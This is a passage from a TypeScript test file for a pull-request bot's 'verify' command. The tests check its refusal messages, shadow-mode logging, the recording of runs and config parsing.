      "The repository's default branch couldn't be read, so nothing was run. Try again later.",
    ]);
    expect(f.logs.map((log) => log.message)).toContain(
      "verify: the repository's default branch is unknown",
    );
    expect(f.recorded).toEqual([]);
  });

  it("says runs can't be recorded when there's no store for them", async () => {
    const f = fake({ policy: POLICY });
    delete f.deps.store.recordVerifyRun;
    await handleConversation(f.deps, job());
    expect(answer(f.replies)).toEqual([
      "This deployment can't record verify runs here, so nothing was run.",
    ]);
    expect(f.logs.map((log) => log.message)).toContain(
      "verify: there's no store to record the run in",
    );
  });

  it("answers `verify plan` with help, not a run", async () => {
    const f = fake({ policy: POLICY, body: "@lgtmoose verify plan" });
    await handleConversation(f.deps, job());
    expect(f.recorded).toEqual([]);
    expect(answer(f.replies)[0]).toContain("verify-plan");
    expect(f.read).not.toContain("tip@main");
  });

  it("logs every refusal instead of posting it in shadow mode", async () => {
    const f = fake({ policy: POLICY, shadow: true, pull: { headRepo: "someone/web" } });
    await handleConversation(f.deps, job());
    expect(f.replies).toEqual([]);
    expect(f.reactions).toEqual([]);
    const shadow = f.logs.find((log) => log.message === "shadow: command reply not posted");
    expect(String(shadow?.fields?.reply)).toContain("never run a pull request from a fork");
  });

  it("still records an accepted run in shadow mode, and only logs the reply", async () => {
    const f = fake({ policy: POLICY, shadow: true });
    await handleConversation(f.deps, job());
    expect(f.replies).toEqual([]);
    expect(f.recorded).toHaveLength(1);
    const shadow = f.logs.find((log) => log.message === "shadow: command reply not posted");
    expect(String(shadow?.fields?.reply)).toContain("Verify run recorded");
  });

  it("can't be read as an invalid ConfigError from elsewhere in the file", () => {
    // Only the verify: block is validated for a run: a bad key elsewhere doesn't refuse one.
    expect(parseVerifyRunsBlock(`gate: { nonsense: 1 }\n${BASE_YAML}`)).toMatchObject({
      environment: "staging",
    });
    expect(() => parseVerifyRunsBlock("verify: [1]")).toThrow(ConfigError);
  });
});
